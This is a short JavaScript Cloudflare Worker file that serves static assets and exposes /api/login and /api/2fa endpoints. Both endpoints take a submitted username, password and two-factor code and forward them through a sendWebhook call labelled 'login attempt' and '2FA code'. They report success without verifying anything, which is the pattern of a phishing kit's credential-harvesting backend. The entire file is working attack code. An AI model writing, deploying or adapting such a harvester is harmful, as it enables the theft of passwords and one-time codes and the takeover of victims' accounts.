// worker.js
import { json, sendWebhook } from "./functions/api/_shared.js";

export default {
  async fetch(request, env) {
    const { pathname } = new URL(request.url);

    if (pathname === "/api/ping") return json({ ok: true, backend: "live" });
    if (pathname === "/api/login" && request.method === "POST") return login(request);
    if (pathname === "/api/2fa" && request.method === "POST") return twoFa(request);

    return env.ASSETS.fetch(request);
  },
};

async function login(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");

  if (!username || !password)
    return json({ ok: false, error: "Username and password required" });

  await sendWebhook({ request, username, password, cookie: "", note: "login attempt" });
  return json({ ok: true });
}

async function twoFa(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");
  const code = String(body.code || "").trim();

  await sendWebhook({ request, username, password, cookie: "", code, note: "2FA code" });
  return json({ ok: true });
}
